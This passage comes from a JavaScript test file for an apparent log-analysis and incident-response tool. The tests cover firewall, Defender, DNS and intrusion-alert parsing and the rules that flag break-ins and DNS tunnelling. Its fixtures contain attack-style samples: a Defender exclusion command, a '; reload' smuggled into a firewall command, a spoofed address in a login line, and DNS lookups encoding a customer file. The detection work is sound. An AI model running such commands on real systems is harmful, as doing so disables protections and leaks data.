  assert.equal(c2('10.0.4.15', '203.0.113.9'), true); assert.equal(c2('203.0.113.9', '10.0.4.15'), false);
  const ips = (severity, action) => analyze(forti('utm', 'ips', `srcip=203.0.113.9 dstip=10.0.5.10 dstport=443 severity="${severity}" action="${action}" attack="Apache.Log4j.Error.Log.Remote.Code.Execution"`)).findings.find(f => f.rule.id === 'ids-attack');
  assert.match(ips('critical', 'detected').summary, /1 not blocked/); assert.match(ips('critical', 'dropped').summary, /All were blocked/); assert.equal(ips('medium', 'detected'), undefined);
  const set = (path, attr) => analyze(forti('event', 'system', `user="admin" ui="GUI(10.0.4.10)" action="Edit" cfgpath="${path}" cfgattr="${attr}"`)).findings.filter(f => f.rule.id === 'router-guard-off').length;
  assert.equal(set('log.syslogd.setting', 'status[enable->disable]'), 1); assert.equal(set('firewall.policy', 'logtraffic[all->disable]'), 1);
  for (const [path, attr] of [['log.syslogd.setting', 'status[disable->enable]'], ['log.syslogd.setting', 'server[10.0.4.30->10.0.4.31]'], ['system.interface', 'status[enable->disable]']]) assert.equal(set(path, attr), 0, path + attr);
});

test('FortiGate: made-up lines meant to stall the page stay quick', () => {
  for (const line of ['date='.repeat(20000), 'a'.repeat(100000), forti('event', 'vpn', 'a="b'.repeat(20000)), forti('event', 'vpn', 'a'.repeat(100000)), forti('event', 'vpn', `ui="${'('.repeat(50000)}"`), 'date=2026-12-24 time=02:13:04 logid="'.repeat(3000)]) {
    const t = performance.now(); parseLogs(line); const ms = performance.now() - t; assert.ok(ms < 250, `${Math.round(ms)} ms: ${line.slice(0, 60)}`);
  }
});

test('a guessed firewall password, a planted VPN account and its first use are one break-in', () => {
  const c = caseOf('fortigate'), s = c.storylines[0], text = responsePlan(s).flatMap(p => p.commands).map(x => x.text);
  assert.deepEqual(c.unparsed, []); assert.equal(c.storylines.length, 1); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.deepEqual([s.src, ...s.also], ['203.0.113.66', '198.51.100.140']);
  for (const id of ['success-after-fail', 'account-change', 'router-guard-off']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.deepEqual(text, ['config system admin\ndelete fortinet-support\nend', 'config user local\nedit backup-vpn\nset status disable\nend']);
  for (const e of c.events) assert.doesNotMatch(describeEvent(e), /undefined/);
});

// pfSense and OPNsense: comma lists from the firewall, sentences from its web page.
const pfLine = (said, program = 'php-fpm[341]') => `Dec 23 23:04:12 fw1 ${program}: ${said}`;
const pfPass = (src, dst, port, action = 'pass', way = 'in') => pfLine(`88,,,1766400112,igb0,match,${action},${way},4,0x0,,64,5000,0,DF,6,tcp,60,${src},${dst},50000,${port},0,S,1,,64240,,mss`, 'filterlog[43211]');

test('pfSense: firewall lines are read in every layout', () => {
  const see = line => { const e = one(line); return [e.parser, e.host, e.type, e.src, e.fields.dst, e.fields.dport, e.time.clock]; };
  assert.deepEqual(see(pfPass('203.0.113.9', '192.0.2.2', 22, 'block')), ['pfsense', 'fw1', 'Firewall deny', '203.0.113.9', '192.0.2.2', 22, 'local']);
  const old = pfPass('10.0.4.9', '192.0.2.80', 443);
  assert.deepEqual(see(`<134>${old}`), ['pfsense', 'fw1', 'Firewall allow', '10.0.4.9', '192.0.2.80', 443, 'local']);
  assert.deepEqual(see(old.replace('fw1 ', ''))[1], undefined, 'pfSense can leave its name out');
  const body = old.split(']: ')[1];
  for (const extra of ['-', '[meta sequenceId="7"]'])
    assert.deepEqual(see(`<134>1 2026-12-23T23:04:12.123456-06:00 fw1.example filterlog 43211 - ${extra} ${body}`), ['pfsense', 'fw1.example', 'Firewall allow', '10.0.4.9', '192.0.2.80', 443, 'abs']);
  assert.deepEqual(see(pfLine('4,,,1000000105,igb0,match,block,in,6,0x00,0x00000,64,tcp,6,40,2001:db8::9,2001:db8::2,50000,3389,0,S,1,,64240,,mss', 'filterlog[1]')).slice(2, 6), ['Firewall deny', '2001:db8::9', '2001:db8::2', 3389]);
  assert.equal(one(pfLine('4,,,1000000103,igb0,match,block,in,4,0x0,,64,1,0,none,1,icmp,84,203.0.113.9,192.0.2.2,request,1234,1', 'filterlog[1]')).fields.dport, undefined, 'a ping has no port');
  assert.equal(parseLogs(pfLine('4,,,1000000103,igb0,match', 'filterlog[1]')).unparsed.length, 1, 'a cut line is not guessed at');
});

test('pfSense: only traffic from inside counts as calling out', () => {
  const c2 = (...a) => ids(analyze(pfPass(...a))).includes('c2-port');
  assert.equal(c2('10.0.4.20', '198.51.100.200', 4444), true);
  assert.equal(c2('10.0.4.20', '198.51.100.200', 443), false);
  assert.equal(c2('10.0.4.20', '198.51.100.200', 4444, 'block'), false);
  assert.equal(c2('203.0.113.9', '10.0.4.20', 4444), false);
});

test('pfSense and OPNsense: logins and changes, and a typed name cannot fake its address', () => {
  const see = said => { const e = one(pfLine(said)); return [e.type, e.user, e.src]; };
  assert.deepEqual(see("/index.php: webConfigurator authentication error for user 'admin' from: 203.0.113.9"), ['Failed login', 'admin', '203.0.113.9']);
  assert.deepEqual(see("/index.php: Web GUI authentication error for 'root' from '203.0.113.9'"), ['Failed login', 'root', '203.0.113.9']);
  assert.deepEqual(see("/index.php: webConfigurator authentication error for user 'x' from: 10.0.4.10' from: 203.0.113.9")[2], '203.0.113.9');
  assert.deepEqual(see("/index.php: Successful login for user 'admin' from: 203.0.113.9 (Local Database)"), ['Successful login', 'admin', '203.0.113.9']);
  assert.deepEqual(see("/index.php: User logged out for user 'admin' from: 203.0.113.9 (Local Database)")[0], 'Session closed');
  assert.deepEqual(see('/firewall_rules_edit.php: Configuration Change: admin@10.0.4.10 (Local Database): Firewall: Rules - saved/edited a firewall rule.'), ['Firewall setting changed', 'admin', '10.0.4.10']);
  assert.deepEqual(see('user root@10.0.4.10 changed configuration to /conf/backup/config-1766.1.xml in /firewall_rules_edit.php made changes'), ['Firewall setting changed', 'root', '10.0.4.10']);
  const made = analyze(pfLine('/system_usermanager.php: Configuration Change: admin@10.0.4.10 (Local Database): Successfully created user helper'));
  assert.equal(made.findings.find(f => f.rule.id === 'account-change').key, 'helper');
  assert.deepEqual(ids(analyze(pfLine('/firewall_rules_edit.php: Configuration Change: admin@10.0.4.10 (Local Database): Firewall: Rules - saved/edited a firewall rule.'))), [], 'an ordinary change is not a finding');
});

test('pfSense: made-up lines meant to stall the page stay quick', () => {
  for (const said of ["webConfigurator authentication error for user '" + "' from: 1.1.1.1 (".repeat(200), 'Configuration Change: ' + 'a@'.repeat(1900), ','.repeat(3900), 'filterlog '.repeat(20000)]) {
    const line = pfLine(said, 'filterlog[1]'), t = performance.now(); parseLogs(line); parseLogs(pfLine(said)); assert.ok(performance.now() - t < 250, said.slice(0, 40));
  }
});

test('a guessed pfSense password, a new account and an opened computer are one break-in', () => {
  const c = caseOf('pfsense'), s = c.storylines[0], text = responsePlan(s).flatMap(p => p.commands).map(x => x.text);
  assert.deepEqual(c.unparsed, []); assert.equal(shortAnswer(c).title, 'This looks like a break-in'); assert.equal(s.src, '203.0.113.88');
  for (const id of ['port-sweep', 'success-after-fail', 'account-change']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.ok(text.includes('easyrule block wan 203.0.113.88'));
  for (const e of c.events) assert.doesNotMatch(describeEvent(e), /undefined/);
});

test('remote access opened to everyone fires; ordinary access list lines do not', () => {
  const opened = line => analyze(line).findings.find(f => f.rule.id === 'remote-opened');
  for (const c of ['access-list out extended permit tcp any host 10.0.5.20 eq 3389', 'access-list out line 3 extended permit tcp any4 any4 eq ssh', 'access-list out extended permit tcp any 10.0.5.0 255.255.255.0 eq 445']) assert.ok(opened(ran(c)), c);
  for (const c of ['access-list 120 permit tcp any host 10.0.5.20 eq 22', 'permit tcp any any eq telnet', '10 permit tcp any host 10.0.5.20 eq 3389']) assert.ok(opened(typed(c)), c);
  for (const c of ['access-list out extended permit tcp any host 10.0.5.10 eq https', 'access-list out extended permit tcp host 198.51.100.4 host 10.0.5.20 eq 3389', 'access-list out extended deny tcp any any eq 3389', 'no access-list out extended permit tcp any any eq 3389', 'access-list out extended permit ip any any', 'write memory']) assert.equal(opened(ran(c)), undefined, c);
  assert.match(opened(ran('access-list out extended permit tcp any host 10.0.5.20 eq 3389')).summary, /port 3389 on 10\.0\.5\.20\./);
  assert.equal(commandsFor('acl', null, [{ parser: 'asa', fields: { command: 'access-list out extended permit tcp any any eq 22; reload' } }]).length, 0);
  for (const c of ['no logging enable', 'no logging host inside 10.0.4.30', 'clear configure access-list']) assert.match(guards(ran(c))[0].title, /^Firewall/, c);
});

test('a guessed VPN password, then remote access opened from the inside, is one break-in', () => {
  const c = caseOf('vpn'), s = c.storylines[0], plan = responsePlan(s), said = plan.map(p => p.text).join('\n');
  assert.deepEqual(c.unparsed, []); assert.equal(c.storylines.length, 1); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  for (const id of ['success-after-fail', 'remote-opened']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.match(said, /End the VPN session that used 10\.9\.0\.23/); assert.doesNotMatch(said, /isolate the internal machine/);
  assert.deepEqual(plan.flatMap(p => p.commands).map(x => x.text), ['shun 203.0.113.140', 'configure terminal\nno access-list outside_in extended permit tcp any host 10.0.5.20 eq 3389\nend', 'vpn-sessiondb logoff name t.brandt noconfirm']);
  assert.deepEqual(attackPath(s).map(x => x.items[0].name), ['203.0.113.140', 't.brandt', 'fw-edge']);
});

test('clear finding filters resets both search and review scope without changing the investigation', () => {
  const finding = { id: 'a', severity: 4, title: 'Login', technique: 'T1110' };
  const state = { findingFilter: 'priority', findingSearch: 'unmatched', verdicts: { a: 'confirmed' }, findings: [finding], notes: { a: 'Reviewed' }, query: 'src:192.0.2.7' };
  assert.equal(findingFiltersActive(state.findingFilter, state.findingSearch), true);
  assert.equal(findingFiltersActive('all', '  '), false);
  assert.equal(findingFiltersActive('all', 'login'), true);
  assert.equal(findingFiltersActive('benign', ''), true);
  assert.deepEqual(filterFindings(state.findings, state.verdicts, state.findingFilter, state.findingSearch), []);
  Object.assign(state, emptyFindingFilters());
  assert.equal(findingFiltersActive(state.findingFilter, state.findingSearch), false);
  assert.deepEqual(filterFindings(state.findings, state.verdicts, state.findingFilter, state.findingSearch), [finding]);
  assert.deepEqual(state.verdicts, { a: 'confirmed' });
  assert.deepEqual(state.notes, { a: 'Reviewed' });
  assert.equal(state.query, 'src:192.0.2.7');
});

// Microsoft Defender events as Event Viewer saves them, with spaces in the names.
const defEvent = (id, sec, data = {}) => winEvent(id, sec, data).replace('<Channel>Security<', '<Channel>Microsoft-Windows-Windows Defender/Operational<');
const caught = (id, sec, more = {}) => defEvent(id, sec, { 'Threat Name': 'Trojan:Win32/Fake.A', 'Severity Name': 'Severe', Path: 'file:_C:\\Users\\pat\\a b.exe; file:_C:\\x.exe', 'Detection User': 'CORP\\pat', 'Process Name': 'C:\\Windows\\explorer.exe', ...more });
const defended = (...xml) => analyze(prepare(xml.join('')).text);

test('Microsoft Defender XML is read, and routine updates raise nothing', () => {
  const r = defended(caught(1116, 1), caught(1117, 2, { 'Action Name': 'Quarantine' }), defEvent(5001, 3), defEvent(5007, 4, { 'Old Value': '', 'New Value': 'HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates\\X = 0x1' }), defEvent(5013, 5), defEvent(2000, 6));
  assert.deepEqual(r.unparsed, []); assert.deepEqual(r.events.map(e => e.type), ['Malware found', 'Malware stopped', 'Antivirus switched off', 'Antivirus settings changed', 'Antivirus change refused', 'Other Windows event']);
  assert.deepEqual([r.events[0].parser, r.events[0].user, r.events[0].fields.threat, r.events[0].fields.path], ['defender', 'pat', 'Trojan:Win32/Fake.A', 'C:\\Users\\pat\\a b.exe']);
  assert.match(describeEvent(r.events[1]), /dealt with Trojan:Win32\/Fake\.A in C:\\Users\\pat\\a b\.exe on FRONT-DESK \(Quarantine\)/);
  assert.deepEqual(defended(defEvent(5007, 4, { 'New Value': 'HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Signature Updates\\X = 0x1' }), defEvent(2000, 6), defEvent(5013, 7)).findings, []);
});

test('malware is urgent only when nothing says it was dealt with', () => {
  const found = (...xml) => { const fs = defended(...xml).findings.filter(f => f.rule.id === 'malware-found'); assert.equal(fs.length, 1); return [fs[0].severity, fs[0].key]; };
  assert.deepEqual(found(caught(1116, 1), caught(1117, 2, { 'Action Name': 'Quarantine' })), [2, 'pat']);
  assert.deepEqual(found(caught(1116, 1), caught(1117, 2, { 'Action Name': 'Remove', 'Detection User': 'NT AUTHORITY\\SYSTEM' })), [2, 'pat'], 'Windows did the removing');
  assert.deepEqual(found(caught(1116, 1)), [4, 'pat']);
  assert.deepEqual(found(caught(1116, 1), caught(1117, 2, { 'Action Name': 'Allow' })), [4, 'pat']);
  assert.deepEqual(found(caught(1116, 1), caught(1118, 2, { 'Action Name': 'Quarantine' }), caught(1117, 3, { 'Action Name': 'Quarantine' })), [2, 'pat'], 'the second try worked');
  assert.match(shortAnswer(defended(caught(1116, 1))).title, /Malware may still be/);
  assert.doesNotMatch(shortAnswer(defended(caught(1116, 1), caught(1117, 2, { 'Action Name': 'Clean' }))).title, /Malware/);
});

test('Defender switched off or told to skip a folder joins the command that did it', () => {
  const skip = defEvent(5007, 20, { 'New Value': 'HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Temp = 0x0' });
  const off = (...xml) => defended(...xml).findings.filter(f => f.rule.id === 'defender-off');
  const [alone] = off(skip); assert.deepEqual([alone.key, alone.confidence], ['FRONT-DESK', 'medium']); assert.match(alone.summary, /skip C:\\Temp\./);
  assert.match(off(defEvent(5001, 1))[0].summary, /^Protection was switched off\.$/);
  const typed = off(winEvent(4688, 10, { SubjectUserName: 'pat', CommandLine: 'powershell Add-MpPreference -ExclusionPath C:\\Temp' }), skip);
  assert.deepEqual(typed.map(f => [f.key, f.evidence.length]), [['pat', 2]]);
  assert.equal(off(defEvent(5007, 1, { 'New Value': 'HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring = 0x0' })).length, 0, 'switched back on');
});

test('the free PDF editor: the second copy got through, and the test file blames nobody', () => {
  const c = caseOf('antivirus');
  assert.deepEqual(c.unparsed, []); assert.equal(shortAnswer(c).title, 'Malware may still be on this computer'); assert.match(shortAnswer(c).text, /on DESK-14/);
  assert.deepEqual(c.findings.map(f => [f.id, f.severity]), [['malware-found:j.park', 4], ['defender-off:j.park', 3], ['malware-found:n.silva', 2]]);
});

test('DNS server logs: lookups, blocks and answers are read, and nothing else passes as one', () => {
  const r = analyze(['Dec 24 10:00:01 dnsmasq[812]: query[A] www.example.org from 192.168.1.20', 'Dec 24 10:00:01 dnsmasq[812]: 14 192.168.1.20/50122 query[HTTPS] www.example.org from 192.168.1.20',
    'Dec 24 10:00:02 dnsmasq[812]: gravity blocked ads.example.net is 0.0.0.0', 'Dec 24 10:00:02 dnsmasq[812]: reply www.example.org is 192.0.2.80',
    '24-Dec-2026 10:00:03.120 queries: info: client @0x7f2a 10.0.0.7#53211 (www.example.org): query: www.example.org IN AAAA +E(0)K (10.0.0.2)',
    'Dec 24 10:00:04 ns-01 named[99]: client 10.0.0.8#53211: query: www.example.org IN TXT + (10.0.0.2)'].join('\n'));
  assert.deepEqual(r.unparsed, []); assert.ok(r.events.every(e => e.parser === 'dns' && e.time)); assert.deepEqual(r.findings, []);
  assert.deepEqual(r.events.map(e => e.type), ['Name looked up', 'Name looked up', 'Name lookup blocked', 'Routine message', 'Name looked up', 'Name looked up']);
  assert.deepEqual(r.events.map(e => e.src), ['192.168.1.20', '192.168.1.20', undefined, undefined, '10.0.0.7', '10.0.0.8']);
  assert.equal(new Date(r.events[4].time.time).toISOString(), '2026-12-24T10:00:03.120Z'); assert.equal(r.events[4].time.clock, 'local'); assert.equal(r.events[5].host, 'ns-01');
  assert.ok(analyze('Dec 24 10:00:01 web-01 app[1]: said dnsmasq[812]: query[A] a.example from 10.0.0.1').events.every(e => e.parser !== 'dns'));
});

test('DNS name and record type pivots isolate parsed values and preserve active scopes', () => {
  const events = parseLogs([
    'Dec 24 10:00:01 dnsmasq[8]: query[A] ads.example.net from 10.0.0.7',
    'Dec 24 10:00:02 dnsmasq[8]: query[AAAA] ADS.EXAMPLE.NET from 10.0.0.7',
    'Dec 24 10:00:03 dnsmasq[8]: gravity blocked ads.example.net is 0.0.0.0',
    'Dec 24 10:00:04 dnsmasq[8]: query[A] other.ads.example.net from 10.0.0.7',
    'Dec 24 10:00:05 dnsmasq[8]: reply ads.example.net is 192.0.2.80',
    '24-Dec-2026 10:00:06.120 queries: info: client @0x7f2a 10.0.0.9#53211 (ads.example.net): query: ads.example.net IN TXT +E(0)K (10.0.0.2)'
  ].join('\n')).events;
  const match = q => events.filter(compile(q)).map(e => e.n);
  assert.equal(events.length, 6);
  assert.deepEqual(match(exactEntityQuery('dnsname', 'ads.example.net')), [1, 2, 3, 6]);
  assert.deepEqual(match('dnsname:ads.example.net'), [1, 2, 3, 4, 6]);
  assert.deepEqual(match('dnsname:=ads.example.net dnstype:=A'), [1]);
  assert.deepEqual(match('dnsname:=ads.example.net dnstype:=txt'), [6]);
  assert.equal(eventFieldFilter(events[0], 'name', 'ads.example.net'), 'dnsname:ads.example.net');
  assert.equal(eventFieldFilter(events[0], 'kind', 'A'), 'dnstype:A');
  assert.equal(eventFieldFilter(events[2], 'kind', 'A'), null);
  const nonDns = { ...events[0], parser: 'json' };
  assert.equal(eventFieldFilter(nonDns, 'name', 'ads.example.net'), null);
  assert.equal(eventFieldFilter(nonDns, 'kind', 'A'), null);
  assert.equal(compile('dnsname:=ads.example.net')(nonDns), false);
  const original = 'src:=10.0.0.7';
  const narrowed = narrowEventQuery(original, eventFieldFilter(events[0], 'name', events[0].fields.name));
  assert.deepEqual(match(narrowed), [1, 2]);
  assert.deepEqual(match(narrowEventQuery(narrowed, 'dnstype:A')), [1]);
  assert.equal(narrowEventQuery('type:"unfinished', 'dnsname:ads.example.net'), null);
});

test('data hidden in lookups needs many different long names under one domain', () => {
  const ask = (n, name) => analyze(Array.from({ length: n }, (_, i) => `Dec 24 10:00:${String(i).padStart(2, '0')} dnsmasq[8]: query[A] ${name(i)} from 10.0.0.9`).join('\n')).findings.filter(f => f.rule.id === 'dns-tunnel');
  const long = i => `${String(i).padStart(2, '0')}${'q9x'.repeat(12)}`;
  const [f] = ask(12, i => `${long(i)}.drop.example.co.uk`);
  assert.match(f.title, /10\.0\.0\.9 may be hiding data in lookups for example\.co\.uk/); assert.equal(f.confidence, 'medium', 'nothing readable inside, and an inside address is no excuse here');
  const both = ask(24, i => `${long(i)}.drop${i % 2}.example`); assert.equal(both.length, 1, 'one finding per computer'); assert.match(both[0].title, /drop0\.example, drop1\.example/);
  assert.deepEqual(ask(11, i => `${long(i)}.drop.example`), [], 'too few');
  assert.deepEqual(ask(40, () => `${long(1)}.drop.example`), [], 'one name again and again');
  assert.deepEqual(ask(40, i => `host-${i}.drop.example`), [], 'short names');
  assert.deepEqual(ask(40, i => `${long(i)}.safeframe.googlesyndication.com`), [], 'a service only its owner can run');
  assert.deepEqual(ask(40, i => `${i}.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.8.b.d.0.1.0.0.2.ip6.arpa`), [], 'reverse lookups');
});

test('text hidden in a lookup is shown decoded', () => {
  const says = code => describeEvent(analyze(`Dec 24 10:00:01 dnsmasq[8]: query[TXT] 01.${code}.drop.example from 10.0.0.9`).events[0]);
  assert.match(says(Buffer.from('FILE customers.csv').toString('hex')), /Hidden in that name: "FILE customers\.csv"/);
  assert.match(says('nbswy3dpfqqhi2djomqgs4zaorugkidtmvrxezlu'), /Hidden in that name: "hello, this is the secret"/);
  assert.doesNotMatch(says('ff00aa'.repeat(8)), /Hidden/); assert.doesNotMatch(says('q9x'.repeat(12)), /Hidden/);
});

test('strange names: one computer, one domain, and the lone long name is left alone', () => {
  const c = caseOf('dns');
  assert.deepEqual(c.unparsed, []); assert.deepEqual(c.findings.map(f => [f.id, f.severity, f.confidence]), [['dns-tunnel:192.168.1.34', 3, 'high']]);
  assert.equal(shortAnswer(c).title, 'A computer may be sending data out');
  assert.match(lookupText(c.findings[0]), /^FILE customers\.csv id,name,email,phone 1,Ana Reyes,ana@example\.com/);
});

const eve = (kind, more = {}, s = 0) => JSON.stringify({ timestamp: `2026-12-23T02:00:${String(s).padStart(2, '0')}.120456+0000`, flow_id: 1, event_type: kind, src_ip: '203.0.113.66', src_port: 5000, dest_ip: '192.168.1.50', dest_port: 80, proto: 'TCP', ...more });
const alarm = (category, severity = 1, action = 'allowed') => ({ alert: { action, gid: 1, signature_id: 9, rev: 1, signature: `Test ${category}`, category, severity } });
const outward = { src_ip: '192.168.1.50', dest_ip: '198.51.100.140', dest_port: 8443 };
const C2 = 'Malware Command and Control Activity Detected', ADMIN = 'Attempted Administrator Privilege Gain';

test('Suricata eve.json: alerts, lookups, requests and drops are read, and the rest is listed', () => {
  const r = analyze([eve('alert', alarm(ADMIN, 1, 'blocked')), eve('alert', { ...alarm(ADMIN), verdict: { action: 'drop' } }), eve('drop'),
    eve('dns', { dns: { type: 'query', rrname: 'a.example', rrtype: 'A' } }), eve('dns', { dns: { version: 3, type: 'request', queries: [{ rrname: 'b.example', rrtype: 'TXT' }] } }), eve('dns', { dns: { type: 'answer', rrname: 'a.example' } }),
    eve('http', { http: { hostname: 'shop.example', url: '/cart', http_method: 'GET', status: 404, length: 12 } }), eve('http', { ...outward, http: { hostname: 'www.example', url: '/x', status: 200 } }), eve('tls'),
    '{"timestamp":"2026-12-23T02:00:09.1+0000","event_type":"stats","stats":{}}'].join('\n'));
  assert.deepEqual(r.unparsed, []); assert.ok(r.events.every(e => e.parser === 'ids' && e.time.clock === 'abs'));
  assert.deepEqual(r.events.map(e => e.type), ['Network alert', 'Network alert', 'Firewall deny', 'Name looked up', 'Name looked up', 'Routine message', 'Web request', 'Website visited', 'Routine message', 'Routine message']);
  assert.deepEqual(r.events.slice(0, 2).map(e => e.fields.blocked), [true, true], 'a verdict can block what the alert allowed');
  assert.deepEqual(r.events.slice(3, 5).map(e => e.fields.name), ['a.example', 'b.example']); assert.equal(r.events[6].fields.status, 404);
  assert.match(describeEvent(r.events[0]), /^The network monitor saw "Test Attempted Administrator Privilege Gain" from 203\.0\.113\.66 to 192\.168\.1\.50 .*and blocked it\.$/);
});

test('network monitor pivots distinguish exact alert name, class and priority from DNS', () => {
  const a = 'Training: "Example"';
  const alert = (signature, category, severity) => eve('alert', { alert: { signature, category, severity, action: 'allowed' } });
  const lines = [
    alert(a, 'Training class', 1), alert(a + ' extra', 'Training class', 2),
    alert(a, 'Other class', 3), alert(undefined, 'Training class', 1),
    eve('dns', { dns: { type: 'query', rrname: 'training.example', rrtype: 'TXT' } }),
    eve('dns', { dns: { type: 'answer', rrname: 'training.example' } }),
    '12/23/2026-02:09:01.120456 [**] [1:2100:3] Training log [**] [Classification: Training class] [Priority: 1] {TCP} 203.0.113.66:38112 -> 192.168.1.50:443'
  ];
  const events = parseLogs(lines.join('\n')).events;
  const match = q => events.filter(compile(q)).map(e => e.n);
  assert.equal(events.length, 7);
  assert.deepEqual(match(exactEntityQuery('alertname', a)), [1, 3]);
  assert.deepEqual(match('alertclass:="Training class" alertpriority:=1'), [1, 4, 7]);
  assert.deepEqual(match('alertpriority:>=2'), [2, 3]);
  assert.deepEqual(match('alertname:="Unnamed alert"'), []);
  assert.deepEqual(match('dnsname:=training.example dnstype:=TXT'), [5]);
  assert.equal(eventFieldFilter(events[0], 'alert', a), 'alertname:' + a);
  assert.equal(eventFieldFilter(events[0], 'kind', 'Training class'), 'alertclass:Training class');
  assert.equal(eventFieldFilter(events[0], 'priority', 1), 'alertpriority:1');
  assert.equal(eventFieldFilter(events[3], 'alert', 'Unnamed alert'), null);
  assert.equal(eventFieldFilter(events[4], 'kind', 'TXT'), 'dnstype:TXT');
  assert.equal(eventFieldFilter(events[4], 'kind', 'Training class'), null);
  assert.equal(eventFieldFilter(events[5], 'name', 'training.example'), null);
  const scope = 'src:=203.0.113.66';
  const narrowed = narrowEventQuery(scope, eventFieldFilter(events[0], 'alert', a));
  assert.deepEqual(match(narrowed), [1, 3]);
  assert.deepEqual(match(narrowEventQuery(narrowed, 'alertpriority:1')), [1]);
  assert.equal(narrowEventQuery('type:"unfinished', 'alertpriority:1'), null);
});

test('one-line alerts from Suricata and Snort are read, alone or through syslog', () => {
  const tail = `[1:2100:3] BOT check-in [**] [Classification: ${C2}] [Priority: 1] {TCP} 192.168.1.50:38112 -> 198.51.100.140:8443`;
  const r = analyze([`12/23/2026-02:09:01.120456  [**] ${tail}`, `12/23-02:09:01.120456 [**] ${tail}`, `12/23/2026-02:09:02.120456  [Drop] [**] ${tail}`, `12/23/2026-02:09:03.120456  [wDrop] [**] ${tail}`,
    `Dec 23 02:09:04 fw-01 snort[77]: ${tail.replace('[**] ', '')}`, `Dec 23 02:09:05 fw-01 suricata[78]: ${eve('alert', { ...outward, ...alarm(C2) })}`,
    '12/23/2026-02:09:06.120456  [**] [1:5:1] "PING" [**] [Priority: 3] {ICMP} 10.0.0.1:8 -> 10.0.0.2:0', '12/23/2026-02:09:07.120456  [**] [1:5:1] Six [**] [Priority: 3] {TCP} fd00:0:0:0:0:0:0:5:4000 -> 2001:db8:0:0:0:0:0:9:443'].join('\n'));
  assert.deepEqual(r.unparsed, []); assert.ok(r.events.every(e => e.type === 'Network alert' && e.time && !e.host), 'the monitor is not the victim');
  assert.deepEqual(r.events.map(e => e.fields.blocked), [false, false, true, false, false, false, false, false], 'wDrop only says it would have been dropped');
  assert.equal(new Date(r.events[0].time.time).toISOString(), '2026-12-23T02:09:01.120Z'); assert.equal(r.events[0].time.clock, 'local');
  assert.deepEqual([r.events[4].src, r.events[4].fields.dst, r.events[4].fields.dport], ['192.168.1.50', '198.51.100.140', 8443]);
  assert.deepEqual([r.events[6].fields.alert, r.events[6].fields.dst, r.events[6].fields.dport], ['PING', '10.0.0.2', undefined]);
  assert.deepEqual([r.events[7].src, r.events[7].fields.dst, r.events[7].fields.dport], ['fd00:0:0:0:0:0:0:5', '2001:db8:0:0:0:0:0:9', 443]);
  assert.ok(analyze(`Dec 23 02:09:04 web-01 app[1]: said snort[77]: ${tail}`).events.every(e => e.parser !== 'ids'), 'another program cannot pass as one');
});

test('network alerts: only serious ones are findings, and a blocked infection still counts', () => {
  const found = (...lines) => analyze(lines.join('\n')).findings.map(f => [f.id, f.severity]);
  assert.deepEqual(found(eve('alert', alarm(ADMIN))), [['ids-attack:203.0.113.66', 3]]);
  assert.deepEqual(found(eve('alert', alarm(ADMIN, 1, 'blocked'))), [['ids-attack:203.0.113.66', 2]]);
  for (const quiet of [alarm('Misc Attack', 2), alarm('Detection of a Network Scan', 3), alarm('Potential Corporate Privacy Violation', 1), alarm(ADMIN, 2)]) assert.deepEqual(found(eve('alert', quiet)), []);
  assert.deepEqual(found(eve('alert', { ...outward, ...alarm(C2, 1, 'blocked') })), [['ids-infected:192.168.1.50', 3]]);
  assert.deepEqual(found(eve('alert', alarm(C2))), [['ids-infected:192.168.1.50', 3]], 'an answer from the control server');
  assert.deepEqual(found(eve('alert', alarm('A Network Trojan was detected'))), [['ids-attack:203.0.113.66', 3]], 'sent from outside, it is an attempt');
});

test('an infection joins the last attack on that computer that got through', () => {
  const join = (...lines) => analyze(lines.join('\n')).storylines.map(s => [s.src, s.findings.map(f => f.rule.id)]);
  const call = eve('alert', { ...outward, ...alarm(C2) }, 30), other = { src_ip: '198.51.100.23' };
  assert.deepEqual(join(eve('alert', alarm(ADMIN), 5), eve('alert', { ...other, ...alarm(ADMIN) }, 9), call), [['198.51.100.23', ['ids-attack', 'ids-infected']]]);
  assert.deepEqual(join(eve('alert', alarm(ADMIN, 1, 'blocked'), 5), call), [], 'blocked');
  assert.deepEqual(join(eve('alert', alarm(ADMIN), 40), call), [], 'too late to be the cause');
  assert.deepEqual(join(eve('alert', { ...alarm(ADMIN), dest_ip: '192.168.1.10' }, 5), call), [], 'another computer');
  const alone = analyze(call); assert.equal(shortAnswer(alone).title, 'A computer may be infected'); assert.match(shortAnswer(alone).text, /192\.168\.1\.50 was in touch with 198\.51\.100\.140/);
});

test('the camera that called home: attack, infection and the blocked one', () => {
  const c = caseOf('camera');
  assert.deepEqual(c.unparsed, []); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  assert.deepEqual(c.findings.map(f => [f.id, f.severity]), [['web-exploit:203.0.113.66', 4], ['ids-infected:192.168.1.50', 4], ['ids-attack:203.0.113.66', 3], ['ids-attack:198.51.100.23', 2]]);
  assert.deepEqual(c.storylines.map(s => s.src), ['203.0.113.66']);
  assert.deepEqual(attackPath(c.storylines[0]).map(s => s.items.map(i => i.name)), [['203.0.113.66'], ['192.168.1.50']]);
  assert.ok(responsePlan(c.storylines[0]).some(s => s.text === 'Disconnect 192.168.1.50 from the network now, but leave it on.'));
});

const { readBadList, onBadList, badListCoverage, filterBadListCoverage } = await import('../js/badlist.js');
test('a known-bad list is read the way people paste it', () => {
  const l = readBadList(['# from a warning', '203.0.113[.]42', 'hxxps://Bad-Site[.]example/login.php', '198.51.100.0/24 ; SBL1', '192.0.2.7:443', '*.evil.example', '0.0.0.0 ads.example', 'D41D8CD98F00B204E9800998ECF8427E',
    '"2026-12-01","http://drop.example/a.exe","malware","https://reports.example/url/9/"', '2001:DB8:0:0::9', 'someone@phish.example', '45.0.0.9 # scanner'].join('\n'));
  assert.deepEqual([...l.ips], ['203.0.113.42', '192.0.2.7', '2001:db8::9', '45.0.0.9']);
  assert.deepEqual([...l.names], ['bad-site.example', 'evil.example', 'ads.example', 'drop.example', 'phish.example'], 'the reference link in a table is not an entry');
